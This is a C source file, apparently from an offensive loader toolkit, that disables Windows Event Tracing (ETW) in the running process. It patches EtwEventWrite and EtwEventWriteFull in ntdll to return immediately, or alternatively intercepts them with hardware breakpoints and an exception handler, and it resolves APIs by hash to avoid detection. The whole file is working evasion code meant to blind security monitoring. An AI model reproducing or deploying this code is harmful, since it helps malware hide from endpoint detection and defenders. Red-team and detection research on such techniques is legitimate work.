#include "Windows.h"
#include "arsenal/etw.h"
#include "hook_context.h"
#include "config.h"
#include "lib/hashing.h"
#include "lib/winapi.h"
#include "lib/hooks.h"
#include "lib/functiondefs.h"
#include "loader_types.h"
#include "lib/syscalls.h"
#include "lib/cstdlib.h"
#include "lib/hwbp.h"
#include "lib/log.h"

#if ETW == ETW_PATCH
Result RemoveETW(PInstance inst) {
    DINFO("Removing ETW using function patching...");
    PBYTE patch_location_full = (PBYTE)xGetProcAddressByHash(xGetModuleHandleByHash(NTDLL_HASH), ETWEVENTWRITEFULL_HASH);
    PBYTE patch_location = (PBYTE)xGetProcAddressByHash(xGetModuleHandleByHash(NTDLL_HASH), ETWEVENTWRITE_HASH);
    SIZE_T size = 1024;
    ULONG old_prot = 0;
    NTSTATUS nt = 0;
    BYTE patch[] = {
        0x33,
        0xc0,  // xor eax, eax
        0xc3   // ret
    };

    PBYTE temp = patch_location;
    if ((nt = NtProtectVirtualMemory(xGetCurrentProcess(), (PVOID)&temp, &size, PAGE_READWRITE, &old_prot)) != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    mem_cpy(patch_location, patch, 3);

    if ((nt = NtProtectVirtualMemory(xGetCurrentProcess(), (PVOID)&temp, &size, old_prot, &old_prot)) != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    temp = patch_location_full;
    if ((nt = NtProtectVirtualMemory(xGetCurrentProcess(), (PVOID)&temp, &size, PAGE_READWRITE, &old_prot)) != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    mem_cpy(patch_location_full, patch, 3);

    if ((nt = NtProtectVirtualMemory(xGetCurrentProcess(), (PVOID)&temp, &size, old_prot, &old_prot)) != 0) {
        return RESULT_NTAPI(nt, "NtProtectVirtualMemory");
    }

    return RESULT_OK;
}
#elif ETW == ETW_PATCHLESS
static LONG CALLBACK EtwEventWriteFullHook(PEXCEPTION_POINTERS exception) {
    if (exception == NULL || exception->ContextRecord == NULL || exception->ExceptionRecord == NULL || exception->ExceptionRecord->ExceptionCode != STATUS_SINGLE_STEP) {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    HMODULE ntdll = xGetModuleHandleByHash(NTDLL_HASH);
    PVOID event_write_full = xGetProcAddressByHash(ntdll, ETWEVENTWRITEFULL_HASH);
    PVOID event_write = xGetProcAddressByHash(ntdll, ETWEVENTWRITE_HASH);

    PCONTEXT context = exception->ContextRecord;
    if ((PVOID)(ULONG_PTR)context->Rip != event_write_full && (PVOID)(ULONG_PTR)context->Rip != event_write) {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    DINFO("ETW event write blocked");
    context->Rax = 0;
    context->Rip = *(ULONG_PTR *)context->Rsp;
    context->Rsp += sizeof(PVOID);
    return EXCEPTION_CONTINUE_EXECUTION;
}

Result RemoveETW(PInstance inst) {
    DINFO("Removing ETW using hardware breakpoints...");

    HwbpHook event_write_full_hook = {0};
    HwbpHook event_write_hook = {0};

    Result result = hwbp_enable_thread_propagation();
    if (RESULT_FAILED(result)) return result;

    PVOID event_write_full = xGetProcAddressByHash(xGetModuleHandleByHash(NTDLL_HASH), ETWEVENTWRITEFULL_HASH);
    result = hwbp_hook(event_write_full, EtwEventWriteFullHook, &event_write_full_hook);
    if (RESULT_FAILED(result)) {
        hwbp_disable_thread_propagation();
        return result;
    }

    PVOID event_write = xGetProcAddressByHash(xGetModuleHandleByHash(NTDLL_HASH), ETWEVENTWRITE_HASH);
    result = hwbp_hook(event_write, EtwEventWriteFullHook, &event_write_hook);
    if (RESULT_FAILED(result)) {
        hwbp_unhook(&event_write_full_hook);
        hwbp_disable_thread_propagation();
        return result;
    }

    return RESULT_OK;
}
#else
Result RemoveETW(PInstance inst) {
    (void)inst;
    return RESULT_OK;
}
#endif

Result etw_initialize_hook(const HookContext *ctx) {
    Result result = RemoveETW(ctx->instance);
    if (RESULT_FAILED(result)) DLOG_RESULT(result, "RemoveETW");
    return RESULT_OK;
}
